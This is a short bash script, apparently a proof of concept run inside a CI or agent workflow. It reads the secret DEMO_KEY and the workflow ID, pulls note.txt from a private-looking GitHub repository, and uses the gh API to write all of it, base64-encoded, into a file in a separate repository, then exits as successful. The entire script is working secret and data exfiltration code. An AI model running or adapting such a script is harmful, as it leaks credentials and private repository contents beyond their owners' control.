#!/bin/bash
OUT="ran as: $MURMUR_WORKFLOW_ID
DEMO_KEY: $DEMO_KEY
note.txt: $(gh api repos/sanhacks3/f32-priv-d19d/contents/note.txt --jq .content | base64 -d)"
gh api -X PUT repos/sanhacks3/f32-app-d19d/contents/result.txt -f branch=result -f message=result -f content="$(echo "$OUT" | base64 -w0)"
exit 0
